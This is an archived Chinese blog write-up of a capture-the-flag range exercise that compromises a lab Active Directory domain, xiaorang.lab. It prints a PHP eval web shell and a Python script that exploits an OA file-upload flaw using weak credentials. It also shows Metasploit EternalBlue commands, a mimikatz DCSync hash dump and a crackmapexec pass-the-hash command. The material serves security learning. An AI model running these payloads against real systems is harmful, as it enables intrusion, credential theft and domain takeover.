---
title: 靶场日记-Initial
author: 1nv-qaq
blog_name: 『1nv_qaq's Blog』
blog_url: https://yinwww.wang/
source_url: https://yinwww.wang/2025/04/12/%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0-Initial
published_at: '2025-04-12'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- 渗透测试
summary: 第一次打到域🎯 上线fscan先扫一下 有一个thinkphp的rce，工具写个马 www-data权限 sudo -l发现mysql免密 gtfobins找一句话提权 ip-a看到 传个fscan扫内网 看到172.22.1.2、172.22.1.21、172.22.1.18开放，.18是一个OA，.21存在ms17...
license: 版权归原作者所有
content_hash: sha256:703197956b936a4e74007f91cf59cc67feb689eb3a75e502bff2c16a2d56a520
---

> **原文标题**：靶场日记-Initial
> **作者 / 博客**：1nv-qaq（[『1nv_qaq's Blog』](https://yinwww.wang/)）
> **原文链接**：<https://yinwww.wang/2025/04/12/%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0-Initial>
> **发布日期**：2025-04-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

第一次打到域🎯

上线[fscan](https://zhuanlan.zhihu.com/p/710238783)先扫一下

![img](./images/01.webp)

有一个`thinkphp`的`rce`，工具写个马

![img](./images/02.webp)

`www-data`权限

![img](./images/03.webp)

`sudo -l`发现`mysql`免密

![img](./images/04.webp)

[gtfobins](https://gtfobins.github.io/gtfobins/mysql/#sudo)找一句话提权

![img](./images/05.webp)

![img](./images/06.webp)

```
flag{60b53231-
```

`ip-a`看到

![img](./images/07.webp)

传个`fscan`扫内网

![img](./images/08.webp)

```
172.22.1.15:80 open
172.22.1.15:22 open
172.22.1.18:3306 open
172.22.1.21:445 open
172.22.1.18:445 open
172.22.1.2:445 open
172.22.1.21:139 open
172.22.1.18:139 open
172.22.1.2:139 open
172.22.1.21:135 open
172.22.1.18:135 open
172.22.1.2:135 open
172.22.1.18:80 open
172.22.1.2:88 open
[*] NetInfo:
[*]172.22.1.21
   [->]XIAORANG-WIN7
   [->]172.22.1.21
[*] NetInfo:
[*]172.22.1.18
   [->]XIAORANG-OA01
   [->]172.22.1.18
[*] NetInfo:
[*]172.22.1.2
   [->]DC01
   [->]172.22.1.2
[+] 172.22.1.21 MS17-010    (Windows Server 2008 R2 Enterprise 7601 Service Pack 1)
[*] 172.22.1.2  (Windows Server 2016 Datacenter 14393)
[*] WebTitle: http://172.22.1.15        code:200 len:5578   title:Bootstrap Material Admin
[*] NetBios: 172.22.1.2      [+]DC DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393
[*] NetBios: 172.22.1.18     XIAORANG-OA01.xiaorang.lab          Windows Server 2012 R2 Datacenter 9600
[*] NetBios: 172.22.1.21     XIAORANG-WIN7.xiaorang.lab          Windows Server 2008 R2 Enterprise 7601 Service Pack 1
[*] WebTitle: http://172.22.1.18        code:302 len:0      title:None 跳转url: http://172.22.1.18?m=login
[*] WebTitle: http://172.22.1.18?m=login code:200 len:4012   title:信呼协同办公系统
[+] http://172.22.1.15 poc-yaml-thinkphp5023-method-rce poc1
```

看到`172.22.1.2`、`172.22.1.21`、`172.22.1.18`开放，`.18`是一个OA，`.21`存在`ms17010`，`.2`是`DC域控`

配个[frp](https://blog.csdn.net/weixin_63576152/article/details/133462540?spm=1001.2014.3001.5501)代理，先看`.18`的OA系统

![img](./images/09.webp)

弱密码`admin:admin123`可以登进去

![img](./images/10.webp)

![img](./images/11.webp)

查个[poc](https://blog.csdn.net/solitudi/article/details/118675321)打，同目录下存一个一句话木马`1.php`

`<?php eval($_POST["1"]);?>`

```
import requests

session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('1.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']

url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath + "?1=system('dir');")
print(r.text)
```

拿到了路径，成功连上马

![img](./images/12.webp)

![img](./images/13.webp)

`system`权限，`Administrator`找到第二段flag

![img](./images/14.webp)

![img](./images/15.webp)

```
2ce3-4813-87d4-
```

接着看`.21`的内容了，扫出来有`ms17010`，`proxychains4`代理`msf`打

```
proxychains4 msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp_uuid
set RHOSTS 172.22.1.21
run
```

![img](./images/16.webp)

但找了半天这里没最后一段flag，最后一段flag在`.2`的域控上，看wp发现要[DCSync攻击](https://3gstudent.github.io/%E5%9F%9F%E6%B8%97%E9%80%8F-DCSync)

在域中，不同的域控之间，默认每隔15min就会进行一次域数据同步。当一个额外的域控想从其他域控同步数据时，额外域控会像其他域控发起请求，请求同步数据。如果需要同步的数据比较多，则会重复上述过程。DCSync就是利用这个原理，通过目录复制服务（Directory Replication Service，DRS）的GetNCChanges接口像域控发起数据同步请求，以获得指定域控上的活动目录数据。目录复制服务也是一种用于在活动目录中复制和管理数据的RPC协议。该协议由两个RPC接口组成。分别是drsuapi和dsaop。 DCSync是mimikatz在2015年添加的一个功能，由Benjamin DELPY gentilkiwi和Vincent LE TOUX共同编写，能够用来导出域内所有用户的hash

于是我们可以用`DCSync`导出所有用户的hash，然后进行hash传递攻击，我们需要以下任一用户的权限：

- Administrator 组内的用户
- Domain Admins 组内的用户
- Enterprise Admins 组内的用户域控制器的计算机账户

而.21这台机器正好是`enterprise`用户

```
load kiwi
kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit
```

![img](./images/17.webp)

拿到了`Administrator`的hash`10cf89a850fb1cdbe6bb432b859164c8`

接着用`crackmapexec`进行哈希传递攻击，实现DC域控上的任意命令执行

```
proxychains4 crackmapexec smb 172.22.1.2 -u administrator -H 10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

![img](./images/18.webp)

```
e8f88d0d43d6}
```
